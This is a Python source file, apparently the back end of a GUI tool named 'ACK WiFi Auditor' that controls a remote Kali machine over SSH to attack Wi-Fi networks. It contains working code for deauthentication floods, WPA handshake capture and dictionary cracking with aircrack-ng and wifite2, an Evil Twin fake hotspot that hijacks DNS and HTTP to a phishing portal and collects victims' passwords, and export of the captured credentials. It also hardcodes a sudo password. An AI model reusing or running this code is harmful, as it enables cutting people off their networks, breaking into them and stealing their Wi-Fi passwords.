                    _, log_full, _ = core.execute_remote(f"cat {log_file} 2>/dev/null", timeout=5)
                    sent = len(re.findall(r"Sending.*DeAuth", log_full or "", re.IGNORECASE))
                    set_state("deauth",
                              progress=f"已持续 {elapsed}s ｜ 已发送 {sent} 个反认证帧",
                              log=(log_full or "")[-600:])
                    __import__('time').sleep(3)

                # 停止：kill aireplay-ng
                core.execute_remote(f"kill {pid} 2>/dev/null; pkill -9 -f aireplay-ng 2>/dev/null", True, timeout=10)
                _, log_final, _ = core.execute_remote(f"cat {log_file} 2>/dev/null", timeout=5)
                sent_total = len(re.findall(r"Sending.*DeAuth", log_final or "", re.IGNORECASE))
                stopped = stop_flags.get("deauth", False)
                elapsed = int(__import__('time').time() - start_time)
                if stopped:
                    set_state("deauth", running=False, done=True, ok=sent_total > 0,
                              message=f"已手动停止 deauth。持续 {elapsed}s，共发送 {sent_total} 个反认证帧。",
                              progress="已停止")
                else:
                    set_state("deauth", running=False, done=True, ok=sent_total > 0,
                              message=f"deauth 结束。持续 {elapsed}s，共发送 {sent_total} 个反认证帧。\n"
                                      f"若客户端仍未掉线，请确认目标是否启用 WPA3/PMF（该类目标不受反认证影响）。",
                              progress="完成")
            except Exception as e:
                import traceback
                set_state("deauth", running=False, done=True, ok=False,
                          message=f"deauth 异常：{e}\n{traceback.format_exc()[-300:]}", progress="出错")
            finally:
                _release("deauth")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_deauth(self):
        stop_flags["deauth"] = True
        return "stopping"

    def get_deauth_state(self):
        return get_state("deauth")

    # ---- 攻击：抓握手包 ----
    def start_handshake(self, bssid, channel):
        """启动抓握手包攻击。"""
        if not core.ssh_connected:
            return "not_connected"
        if not core.monitor_interface:
            return "no_monitor"
        occupied = _try_acquire("handshake")
        if occupied:
            return f"busy:{occupied}"

        set_state("handshake", running=True, done=False, ok=False, message="", progress="启动抓包...",
                  log="")
        stop_flags["handshake"] = False

        def worker():
            try:
                mon = core.monitor_interface
                if not core.lock_channel(channel):
                    set_state("handshake", running=False, done=True, ok=False,
                              message=f"锁定信道 {channel} 失败", progress="失败")
                    return

                set_state("handshake", progress=f"信道 {channel} 已锁定，启动 airodump-ng 抓包 + deauth 触发握手...")

                cap_prefix = f"{core.WORK_DIR}/hs/handshake"
                core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; pkill -9 -f aireplay-ng 2>/dev/null; sleep 1", True, timeout=10)
                core.execute_remote(f"rm -f {cap_prefix}-*", True, timeout=10)

                # airodump-ng 抓指定 BSSID 的握手包
                log_file = f"{core.WORK_DIR}/logs/handshake.log"
                cmd = (f"airodump-ng --bssid {bssid} --channel {channel} "
                       f"--write {cap_prefix} --output-format pcap {mon}")

                wrapped = f"nohup bash -c \"{cmd}\" > {log_file} 2>&1 & echo PID=$!"
                rc, out, err = core.execute_remote(wrapped, True, timeout=15)
                pid = ""
                for line in (out or "").splitlines():
                    if "PID=" in line:
                        pid = line.split("=")[-1].strip()
                        break
                if not pid:
                    _, pgrep_out, _ = core.execute_remote("pgrep -f airodump-ng | head -1", timeout=5)
                    pid = (pgrep_out or "").strip().splitlines()[-1].strip() if pgrep_out.strip() else ""

                if not pid.isdigit():
                    set_state("handshake", running=False, done=True, ok=False,
                              message=f"启动 airodump-ng 失败：{err or out}", progress="失败")
                    return

                set_state("handshake", progress=f"抓包运行中 (PID {pid})，每 5 秒发 deauth 触发握手...")

                # 每 5 秒发一次 deauth 触发客户端重新握手
                deauth_count = 0
                start_time = __import__('time').time()
                last_deauth = 0
                while True:
                    if stop_flags.get("handshake"):
                        break
                    elapsed = int(__import__('time').time() - start_time)

                    # 每 5 秒发一次 deauth（同步执行，等 aireplay-ng 发完）
                    if elapsed - last_deauth >= 5:
                        last_deauth = elapsed
                        deauth_count += 1
                        set_state("handshake",
                                  progress=f"发第 {deauth_count} 次 deauth... ({elapsed}s)",
                                  log=f"aireplay-ng -0 1 -a {bssid} {mon}")
                        # 同步发 deauth，等它完成（timeout 8 秒）
                        core.execute_remote(
                            f"timeout 5 aireplay-ng -0 1 -a {bssid} {mon} 2>&1 | tail -2",
                            True, timeout=10)

                    # 检查 cap 文件里有没有 EAPOL
                    # tcpdump 可能输出多行(统计+错误)，用正则提取第一个纯数字串，避免 int() 解析 '0\n0' 之类
                    _, cap_check, _ = core.execute_remote(
                        f"tcpdump -r {cap_prefix}-01.cap 2>/dev/null | grep -c EAPOL || true", timeout=10)
                    m = __import__('re').search(r'\d+', cap_check or "")
                    eapol_count = int(m.group()) if m else 0
                    _, log_tail, _ = core.execute_remote(f"tail -3 {log_file} 2>/dev/null", timeout=5)

                    if eapol_count > 0:
                        set_state("handshake",
                                  progress=f"已抓到 {eapol_count} 个 EAPOL 握手包！({elapsed}s, deauth {deauth_count} 次)",
                                  log=(log_tail or "")[-500:])
                        break

                    set_state("handshake",
                              progress=f"等待握手包... ({elapsed}s) deauth {deauth_count} 次 EAPOL: {eapol_count}",
                              log=(log_tail or "")[-500:])
                    __import__('time').sleep(2)

                # 停止抓包
                stopped = stop_flags.get("handshake", False)
                core.execute_remote(f"kill {pid} 2>/dev/null; pkill -9 -f airodump-ng 2>/dev/null; pkill -9 -f aireplay-ng 2>/dev/null", True, timeout=10)

                # 检查结果
                _, cap_final, _ = core.execute_remote(f"ls -la {cap_prefix}-* 2>&1", timeout=5)
                if stopped:
                    set_state("handshake", running=False, done=True, ok=True,
                              message=f"已手动停止抓包。\n\n--- 文件 ---\n{cap_final}\n\n--- 日志 ---\n{log_tail or ''}",
                              progress="已停止")
                else:
                    set_state("handshake", running=False, done=True, ok=True,
                              message=f"抓包结束。\n\n--- 文件 ---\n{cap_final}\n\n--- 日志 ---\n{log_tail or ''}",
                              progress="完成")
            except Exception as e:
                import traceback
                set_state("handshake", running=False, done=True, ok=False,
                          message=f"抓包异常：{e}\n{traceback.format_exc()[-300:]}", progress="出错")
            finally:
                _release("handshake")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_handshake(self):
        stop_flags["handshake"] = True
        return "stopping"

    def get_handshake_state(self):
        return get_state("handshake")

    def get_handshake_cap_data(self):
        """下载远端 .cap 文件，弹原生保存对话框让用户选位置"""
        try:
            _, cap_files, _ = core.execute_remote("ls /tmp/ack/hs/*.cap 2>/dev/null | head -1", timeout=5)
            cap_path = (cap_files or "").strip().splitlines()[0] if cap_files.strip() else ""
            if not cap_path:
                return {"ok": False, "error": "没有找到 .cap 文件"}
            # base64 编码下载
            _, b64, _ = core.execute_remote(f"base64 -w0 {cap_path}", timeout=30)
            import base64
            data = base64.b64decode(b64.strip())
            # 弹原生保存对话框（tkinter）让用户选位置
            save_path = self._native_save_dialog("handshake.cap", "CAP files (*.cap)|*.cap|All files (*.*)|*.*")
            if not save_path:
                return {"ok": False, "cancelled": True}
            # 写文件到用户选的位置
            with open(save_path, "wb") as f:
                f.write(data)
            return {"ok": True, "path": save_path, "size": len(data)}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def _native_save_dialog(self, default_name, file_types):
        """用 tkinter 弹原生另存为对话框，返回用户选的路径"""
        try:
            import tkinter as tk
            from tkinter import filedialog
            root = tk.Tk()
            root.withdraw()
            root.attributes('-topmost', True)
            # file_types 格式: "CAP files (*.cap)|*.cap|All files (*.*)|*.*"
            types = []
            parts = file_types.split("|")
            for i in range(0, len(parts) - 1, 2):
                types.append((parts[i], parts[i+1]))
            path = filedialog.asksaveasfilename(
                initialfile=default_name,
                defaultextension=".cap",
                filetypes=types,
                title="保存握手包"
            )
            root.destroy()
            return path or ""
        except Exception as e:
            # tkinter 失败则回退到 Downloads 目录
            import os
            dl = os.path.join(os.path.expanduser("~"), "Downloads", default_name)
            return dl

    def crack_handshake(self, wordlist="/usr/share/wordlists/rockyou.txt"):
        """用 aircrack-ng + 字典破解抓到的握手包"""
        try:
            _, cap_files, _ = core.execute_remote("ls /tmp/ack/hs/*.cap 2>/dev/null | head -1", timeout=5)
            cap_path = (cap_files or "").strip().splitlines()[0] if cap_files.strip() else ""
            if not cap_path:
                return {"ok": False, "error": "没有 .cap 文件"}
            set_state("handshake", progress="正在用字典破解...")
            # aircrack-ng 跑字典
            _, out, err = core.execute_remote(f"echo kali | sudo -S aircrack-ng -w {wordlist} {cap_path} 2>&1", True, timeout=120)
            out = out or ""
            # 检测是否破解成功
            if "KEY FOUND" in out or "key found" in out.lower():
                # 提取密码
                import re
                m = re.search(r"KEY FOUND! \[ (.+) \]", out)
                pwd = m.group(1) if m else "?"
                return {"ok": True, "cracked": True, "password": pwd, "log": out[-1000:]}
            else:
                return {"ok": True, "cracked": False, "log": out[-1000:]}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    # ---- EvilTwin 钓鱼热点 ----
    def start_evil_twin(self, ssid, bssid, channel):
        if task_state["evil"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        occupied = _try_acquire("evil")
        if occupied:
            return f"busy:{occupied}"
        stop_flags["evil"] = False
        set_state("evil", running=True, done=False, ok=False,
                  message="", progress=f"搭建假热点 {ssid}...")

        def worker():
            try:
                if not core.ensure_adapter_and_monitor():
                    set_state("evil", running=False, done=True, ok=False,
                              message="监听网卡未就绪", progress="失败")
                    return
                mon = core.monitor_interface
                evil_dir = f"{core.WORK_DIR}/evil"

                def _log(text):
                    """同时更新 state 和推到日志窗口"""
                    set_state("evil", progress=text)
                    try:
                        log_window.evaluate_js(f"appendLog({__import__('json').dumps(text)})")
                    except Exception:
                        pass

                def _log_raw(tag, text):
                    """推详细原始输出到日志窗口"""
                    try:
                        log_window.evaluate_js(f"appendLog({__import__('json').dumps('['+tag+'] '+text)})")
                    except Exception:
                        pass

                _log(f"[1/7] 检查监听网卡: {mon}")

                # 信道锁定
                core.lock_channel(channel)
                _log(f"[2/7] 信道 {channel} 已锁定")

                # 清理旧的
                _log("[3/7] 清理旧进程和旧数据...")
                core.execute_remote("pkill -9 -f airbase-ng 2>/dev/null; pkill -9 -f dnsmasq 2>/dev/null; pkill -9 -f portal.py 2>/dev/null; sleep 1", True, timeout=15)
                core.execute_remote(f"rm -f {evil_dir}/creds.txt {evil_dir}/visits.txt", True, timeout=10)

                # 上传 portal.py
                _log("[4/7] 上传钓鱼页面脚本...")
                core.execute_remote(
                    f"mkdir -p {evil_dir} && cat > {evil_dir}/portal.py <<'PYEOF'\n"
                    + core.PORTAL_SCRIPT +
                    "\nPYEOF\nchmod 755 " + f"{evil_dir}/portal.py")

                # dnsmasq 配置
                core.execute_remote(f"cat > {evil_dir}/dnsmasq.conf <<'EOF'\n"
                    "interface=at0\n"
                    "bind-interfaces\n"
                    "except-interface=lo\n"
                    "dhcp-range=10.0.0.10,10.0.0.100,8h\n"
                    "dhcp-option=3,10.0.0.1\n"
                    "dhcp-option=6,10.0.0.1\n"
                    "address=/#/10.0.0.1\n"
                    "no-resolv\n"
                    "log-queries\n"
                    "log-dhcp\n"
                    f"EOF\nchmod 644 {evil_dir}/dnsmasq.conf")
                core.execute_remote("systemctl stop dnsmasq 2>/dev/null; systemctl stop hostapd 2>/dev/null", True, timeout=20)

                # 启动 airbase-ng
                _log("[5/7] 启动伪造热点 (airbase-ng)...")
                core.execute_remote(f"nohup airbase-ng -e {core.q(ssid)} -c {channel} -P -v {mon} > {evil_dir}/airbase.log 2>&1 &", True, timeout=15)
                __import__('time').sleep(5)

                # 检查 airbase 是否活着
                _, ps, _ = core.execute_remote("pgrep -f airbase-ng | head -1", timeout=5)
                if not ps.strip():
                    _, err, _ = core.execute_remote(f"tail -20 {evil_dir}/airbase.log", timeout=5)
                    _log_raw("airbase 错误", err or "(空)")
                    set_state("evil", running=False, done=True, ok=False,
                              message=f"airbase-ng 启动失败：\n{err}", progress="失败")
                    return
                _, ab_log, _ = core.execute_remote(f"tail -10 {evil_dir}/airbase.log", timeout=5)
                _log_raw("airbase", ab_log or "")

                # 配置 at0
                _log("[6/7] 配置 at0 网卡与 NAT...")
                core.remote_root(
                    "ip link set at0 up; sleep 1; ip addr add 10.0.0.1/24 dev at0; "
                    "sysctl -w net.ipv4.ip_forward=1; "
                    "iptables -t nat -A PREROUTING -i at0 -p tcp --dport 80 "
                    "! -d 10.0.0.1 -j DNAT --to-destination 10.0.0.1:80")

                # 启动 dnsmasq
                _log("[7/7] 启动 DHCP/DNS 劫持 + 钓鱼页面...")
                core.execute_remote(f"nohup dnsmasq -C {evil_dir}/dnsmasq.conf --no-daemon > {evil_dir}/dnsmasq.log 2>&1 &", True, timeout=10)
                __import__('time').sleep(2)
                core.execute_remote(f"nohup python3 {evil_dir}/portal.py > {evil_dir}/portal.log 2>&1 &", True, timeout=10)
                __import__('time').sleep(2)

                # 自检
                check = core.remote_root(
                    "ip -4 addr show at0 2>/dev/null | grep inet || echo MISSING_AT0; "
                    "ss -tln 2>/dev/null | grep ':80 ' || echo MISSING_HTTP; "
                    "ss -uln 2>/dev/null | grep ':53 ' || echo MISSING_DNS")
                _log(f"假热点已上线: {ssid} | 网关 10.0.0.1")
                _log_raw("自检", check[1] if isinstance(check, tuple) else str(check))

                # 轮询捕获结果 + 详细日志
                last_ab = 0
                last_dns = 0
                last_portal = 0
                while not stop_flags["evil"]:
                    __import__('time').sleep(3)
                    _, creds, _ = core.execute_remote(f"cat {evil_dir}/creds.txt 2>/dev/null", timeout=5)
                    _, visits, _ = core.execute_remote(f"wc -l < {evil_dir}/visits.txt 2>/dev/null", timeout=5)
                    cred_lines = [l for l in (creds or "").strip().split("\n") if l.strip()]

                    # 读各组件日志增量
                    _, ab_new, _ = core.execute_remote(f"tail -c +{last_ab+1} {evil_dir}/airbase.log 2>/dev/null", timeout=5)
                    if ab_new:
                        last_ab += len(ab_new.encode('utf-8', errors='ignore'))
                        _log_raw("airbase", ab_new[-300:])
                    _, dns_new, _ = core.execute_remote(f"tail -c +{last_dns+1} {evil_dir}/dnsmasq.log 2>/dev/null", timeout=5)
                    if dns_new:
                        last_dns += len(dns_new.encode('utf-8', errors='ignore'))
                        _log_raw("dnsmasq", dns_new[-300:])
                    _, po_new, _ = core.execute_remote(f"tail -c +{last_portal+1} {evil_dir}/portal.log 2>/dev/null", timeout=5)
                    if po_new:
                        last_portal += len(po_new.encode('utf-8', errors='ignore'))
                        _log_raw("portal", po_new[-300:])

                    set_state("evil",
                              progress=f"假热点运行中 | 访客 {visits.strip() or '0'} | 捕获 {len(cred_lines)} 条",
                              log=(creds or "暂无捕获")[-400:])

                # 停止
                _log("正在停止并清理...")
                core.execute_remote("pkill -9 -f airbase-ng 2>/dev/null; pkill -9 -f dnsmasq 2>/dev/null; pkill -9 -f portal.py 2>/dev/null", True, timeout=10)
                core.evil_twin_cleanup()

                _, creds, _ = core.execute_remote(f"cat {evil_dir}/creds.txt 2>/dev/null", timeout=5)
                cred_lines = [l for l in (creds or "").strip().split("\n") if l.strip()]
                msg = "=== EvilTwin 已停止 ===\n\n捕获的凭证：\n"
                msg += "\n".join(cred_lines) if cred_lines else "（暂无捕获）"
                set_state("evil", running=False, done=True, ok=True,
                          message=msg, progress="已停止")
            except Exception as e:
                set_state("evil", running=False, done=True, ok=False,
                          message=f"EvilTwin 异常：{e}", progress="出错")
                try:
                    core.execute_remote("pkill -9 -f airbase-ng; pkill -9 -f dnsmasq; pkill -9 -f portal.py", True, timeout=10)
                    core.evil_twin_cleanup()
                except Exception:
                    pass
            finally:
                _release("evil")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_evil_twin(self):
        stop_flags["evil"] = True
        return "stopping"

    def get_evil_twin_state(self):
        return get_state("evil")

    def clear_scan(self):
        try:
            core.gui_clear_scan()
            # 同时清空 scan state 里的 rows，避免下次 get_scan_state 返回旧数据
            with state_lock:
                task_state["scan"]["rows"] = ""
                task_state["scan"]["message"] = ""
                task_state["scan"]["progress"] = ""
            return "ok"
        except Exception as e:
            return str(e)

    def grab_clients(self, bssids=None, duration=8):
        """锁信道补抓客户端。bssids=None 表示全部网络，传列表只补抓指定的。"""
        if not core.ssh_connected:
            return "not_connected"
        if task_state["grab"]["running"]:
            return "already"
        occupied = _try_acquire("grab")
        if occupied:
            return f"busy:{occupied}"

        stop_flags["grab"] = False
        set_state("grab", running=True, done=False, ok=False, message="", progress="准备补抓客户端...", log="")

        def worker():
            try:
                ok = core.ensure_adapter_and_monitor()
                if not ok:
                    set_state("grab", running=False, done=True, ok=False,
                              message="监听网卡未就绪", progress="失败")
                    return
                mon = core.monitor_interface

                # 确定要补抓的网络
                if bssids and bssids != "all":
                    targets = [n for n in core.wifi_networks if n["bssid"] in bssids]
                else:
                    targets = list(core.wifi_networks)

                if not targets:
                    set_state("grab", running=False, done=True, ok=False,
                              message="没有可补抓的网络", progress="无目标")
                    return

                set_state("grab", progress=f"开始补抓 {len(targets)} 个网络的客户端...")

                for idx, net in enumerate(targets):
                    if stop_flags["grab"]:
                        break
                    ch = net.get("channel", "")
                    bssid = net.get("bssid", "")
                    ssid = net.get("ssid", "")
                    if not ch or not bssid:
                        continue

                    set_state("grab",
                              progress=f"[{idx+1}/{len(targets)}] 锁信道 {ch} 抓 {ssid} ({bssid})...",
                              log=f"正在扫描 {ssid}...")

                    # 锁信道
                    core.lock_channel(ch)
                    core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; sleep 1", True, timeout=10)
                    core.execute_remote(f"rm -f {core.WORK_DIR}/cli-*.csv", True, timeout=10)

                    # 锁信道跑 8 秒
                    cli_cmd = (f"cd {core.WORK_DIR} && timeout -s INT {duration} "
                               f"airodump-ng -c {ch} --bssid {bssid} "
                               f"--write-interval 3 --output-format csv -w cli {mon}")
                    core.execute_remote(f"nohup bash -c \"{cli_cmd}\" > {core.WORK_DIR}/logs/cli.log 2>&1 &",
                                        True, timeout=10)
                    __import__('time').sleep(duration + 2)
                    core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null", True, timeout=10)

                    # 读 CSV
                    _, cli_csv, _ = core.execute_remote(f"cat {core.WORK_DIR}/cli-*.csv 2>/dev/null", timeout=10)
                    if cli_csv:
                        new_count = core.count_clients(cli_csv, bssid)
                        # 更新到列表（取较大值）
                        for n in core.wifi_networks:
                            if n["bssid"] == bssid:
                                old = int(n.get("clients", "0") or 0)
                                if new_count > old:
                                    n["clients"] = str(new_count)
                                    n["clients_updated"] = True
                                break
                        set_state("grab",
                                  progress=f"[{idx+1}/{len(targets)}] {ssid}: {new_count} 个客户端",
                                  log=f"{ssid} -> {new_count} 个客户端")
                    else:
                        set_state("grab",
                                  progress=f"[{idx+1}/{len(targets)}] {ssid}: 无数据",
                                  log=f"{ssid}: 未抓到数据")

                # 完成
                total_clients = sum(int(n.get("clients", "0") or 0) for n in core.wifi_networks)
                set_state("grab", running=False, done=True, ok=True,
                          message=f"补抓完成。共 {len(core.wifi_networks)} 个网络，{total_clients} 个客户端",
                          progress=f"完成，{total_clients} 个客户端")
            except Exception as e:
                set_state("grab", running=False, done=True, ok=False,
                          message=f"补抓异常：{e}", progress="出错")
            finally:
                _release("grab")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_grab(self):
        stop_flags["grab"] = True
        return "stopping"

    def get_grab_state(self):
        return get_state("grab")
    def start_wifite(self, minutes=20):
        if task_state["wifite"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        occupied = _try_acquire("wifite")
        if occupied:
            return f"busy:{occupied}"
        stop_flags["wifite"] = False
        set_state("wifite", running=True, done=False, ok=False,
                  message="", progress=f"启动 wifite2，运行 {minutes} 分钟...")

        def worker():
            try:
                if not core.ensure_adapter_and_monitor():
                    set_state("wifite", running=False, done=True, ok=False,
                              message="监听网卡未就绪", progress="失败")
                    return
                set_state("wifite", progress="启动 wifite2 扫描所有网络...")
                # 后台跑，实时读日志
                log_file = f"{core.WORK_DIR}/logs/wifite_run.log"
                core.execute_remote("pkill -9 -f wifite 2>/dev/null; sleep 1", True, timeout=10)
                core.execute_remote(f"rm -f {log_file}", True, timeout=5)
                cmd = (f"cd {core.WORK_DIR} && "
                       f"script -qec \"wifite --dict /usr/share/wordlists/rockyou.txt "
                       f"--kill -mac -p 90\" {log_file} 2>&1 &")
                core.execute_remote(cmd, True, timeout=15)

                # 轮询日志
                max_wait = int(minutes) * 60
                start = __import__('time').time()
                last_size = 0
                while not stop_flags["wifite"]:
                    elapsed = int(__import__('time').time() - start)
                    if elapsed >= max_wait:
                        break
                    __import__('time').sleep(2)
                    # 读新增日志
                    _, new_log, _ = core.execute_remote(
                        f"tail -c +{last_size + 1} {log_file} 2>/dev/null", timeout=5)
                    if new_log:
                        last_size += len(new_log.encode('utf-8', errors='ignore'))
                        # 推到日志窗口
                        try:
                            log_window.evaluate_js(f"appendLog({__import__('json').dumps(new_log)})")
                        except Exception:
                            pass
                    # 读破解结果
                    _, cracked, _ = core.execute_remote(
                        "cat /root/.wifite/cracked.json 2>/dev/null", timeout=5)
                    cracked_lines = [l for l in (cracked or "").strip().split("\n") if l.strip()]
                    set_state("wifite",
                              progress=f"运行中 {elapsed}s/{max_wait}s ｜ 已破解 {len(cracked_lines)} 个",
                              log=new_log[-400:] if new_log else "")

                # 停止
                core.execute_remote("pkill -INT wifite 2>/dev/null", True, timeout=10)
                __import__('time').sleep(2)
                core.execute_remote("pkill -9 -f wifite 2>/dev/null", True, timeout=10)

                # 最终读已采集数据
                _, cracked, _ = core.execute_remote(
                    "cat /root/.wifite/cracked.json 2>/dev/null; "
                    "ls -la /root/.wifite/ 2>/dev/null", timeout=10)
                _, tail, _ = core.execute_remote(f"tail -50 {log_file} 2>/dev/null", timeout=10)
                msg = "=== wifite2 运行结束 ===\n\n"
                msg += "--- 已采集数据 ---\n"
                msg += (cracked or "（暂无破解结果）") + "\n\n--- 运行日志尾部 ---\n"
                msg += (tail or "")[-1500:]
                set_state("wifite", running=False, done=True, ok=True,
                          message=msg, progress="运行结束")
            except Exception as e:
                set_state("wifite", running=False, done=True, ok=False,
                          message=f"wifite 异常：{e}", progress="出错")
            finally:
                _release("wifite")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_wifite(self):
        """优雅停止 wifite：杀进程后输出已采集数据"""
        stop_flags["wifite"] = True
        try:
            core.execute_remote("pkill -INT wifite", True, timeout=10)
        except Exception:
            pass
        set_state("wifite", progress="正在停止并保存已采集数据...")
        return "stopping"

    def get_wifite_state(self):
        return get_state("wifite")

    # ---- 日志窗口控制 ----
    def open_log_window(self, title="实时日志"):
        """动态创建/显示日志窗口"""
        global log_window, api
        try:
            # 如果已有窗口，尝试 show
            if log_window:
                try:
                    log_window.show()
                    log_window.raise_()
                    return "ok"
                except Exception:
                    log_window = None  # 窗口已销毁，重建
            # 动态创建新日志窗口
            log_window = webview.create_window(
                "实时日志",
                os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui", "log.html"),
                js_api=self,  # 用 self 作为 js_api（Api 实例）
                width=650, height=450,
                x=300, y=200,
                min_size=(400, 250),
                frameless=False,
            )
            return "created"
        except Exception as e:
            return f"error:{e}"

    def push_log(self, text):
        """往日志队列追加一行"""
        try:
            import datetime
            ts = datetime.datetime.now().strftime("%H:%M:%S")
            line = f"[{ts}] {text}"
            with _log_lock:
                _log_buffer.append(line)
                if len(_log_buffer) > 2000:
                    del _log_buffer[:500]
            return "ok"
        except Exception:
            return "ok"

    def get_log_since(self, idx=0):
        """前端轮询：返回 idx 之后的新日志"""
        try:
            with _log_lock:
                total = len(_log_buffer)
                new_lines = _log_buffer[idx:] if idx < total else []
            return {"idx": total, "lines": new_lines}
        except Exception:
            return {"idx": 0, "lines": []}

    def clear_log(self):
        with _log_lock:
            _log_buffer.clear()
        return "ok"

    def get_active_task(self):
        """返回当前占用的任务名，空表示空闲"""
        return active_task["name"]

    # ---- 导出（直接保存到桌面，不弹对话框避免死锁） ----
    def _get_export_dir(self):
        """获取桌面导出目录"""
        import os
        desktop = os.path.join(os.path.expanduser("~"), "Desktop")
        if not os.path.isdir(desktop):
            desktop = os.path.expanduser("~")
        out_dir = os.path.join(desktop, "ACK_WiFi_Export")
        os.makedirs(out_dir, exist_ok=True)
        return out_dir

    def get_scan_csv_data(self):
        """返回扫描 CSV 内容（前端弹保存对话框）"""
        import csv, io
        nets = core.wifi_networks
        if not nets:
            return "no_data"
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["SSID", "BSSID", "频段", "信道", "信号", "加密", "客户端数"])
        for n in nets:
            w.writerow([n.get("ssid",""), n.get("bssid",""), n.get("band",""),
                        n.get("channel",""), n.get("signal",""),
                        n.get("security",""), n.get("clients","0")])
        return buf.getvalue()

    def get_capture_csv_data(self):
        """返回捕获凭证 CSV 内容"""
        import csv, io
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(f"cat {core.WORK_DIR}/evil/creds.txt 2>/dev/null", timeout=10)
        rows = []
        for line in (text or "").splitlines():
            parts = line.split("\t")
            if len(parts) >= 2:
                rows.append(parts)
        if not rows:
            return "no_data"
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["时间", "客户端IP", "密码"])
        for r in rows:
            w.writerow(r)
        return buf.getvalue()

    def get_wifite_json_data(self):
        """返回 wifite 破解 JSON 内容"""
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(
            "cat /root/.wifite/cracked.json 2>/dev/null", timeout=10)
        if not text or "No such file" in text:
            return "no_data"
        return text


def _center_window_hwnd(win, w, h):
    """窗口 shown 后用 Win32 API 强制居中。
    不依赖 win.hwnd（CEF/EdgeChromium 后端不一定暴露），
    用 EnumWindows 按进程 PID 找到主窗口最稳。"""
    try:
        import ctypes
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32

        # 1) 优先用 pywebview 暴露的 hwnd
        hwnd = None
        try:
            hwnd = win.hwnd
        except Exception:
            hwnd = None

        # 2) 兜底：EnumWindows 找本进程的可见顶层窗口
        if not hwnd:
            pid = kernel32.GetCurrentProcessId()
            found = []

            @ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)
            def enum_cb(h, lparam):
                # 只看可见、有标题栏的顶层窗口
                if not user32.IsWindowVisible(h):
                    return True
                wpid = wintypes.DWORD()
                user32.GetWindowThreadProcessId(h, ctypes.byref(wpid))
                if wpid.value != pid:
                    return True
                # 排除隐藏的工具窗口：必须有 WS_CAPTION
                style = user32.GetWindowLongW(h, -16)  # GWL_STYLE
                if not (style & 0x00C00000):  # WS_CAPTION
                    return True
                found.append(h)
                return True

            user32.EnumWindows(enum_cb, 0)
            if found:
                hwnd = found[0]

        if not hwnd:
            return

        # 3) 取主显示器分辨率
        sw = user32.GetSystemMetrics(0)
        sh = user32.GetSystemMetrics(1)

        # 4) 取窗口实际矩形
        rect = wintypes.RECT()
        user32.GetWindowRect(hwnd, ctypes.byref(rect))
        real_w = rect.right - rect.left
        real_h = rect.bottom - rect.top

        x = (sw - real_w) // 2
        y = (sh - real_h) // 2
        if y < 0:
            y = 0

        # SWP_NOSIZE | SWP_NOZORDER | SWP_NOACTIVATE
        user32.SetWindowPos(hwnd, 0, int(x), int(y), 0, 0, 0x0001 | 0x0004 | 0x0010)
    except Exception:
        pass


def main():
    global window, log_window
    api = Api()

    w, h = 1080, 720

    window = webview.create_window(
        "ACK WiFi Auditor",
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui", "index.html"),
        js_api=api,
        width=w, height=h,
        min_size=(900, 600),
        frameless=False,
    )

    # shown 事件触发后再强制居中（DPI 缩放 / 多显示器 / pywebview 默认摆位全踩过）
    window.events.shown += lambda: _center_window_hwnd(window, w, h)

    # 日志窗口不预创建，点侧边栏时动态创建（open_log_window）

    webview.start(debug=False)


if __name__ == "__main__":
    main()
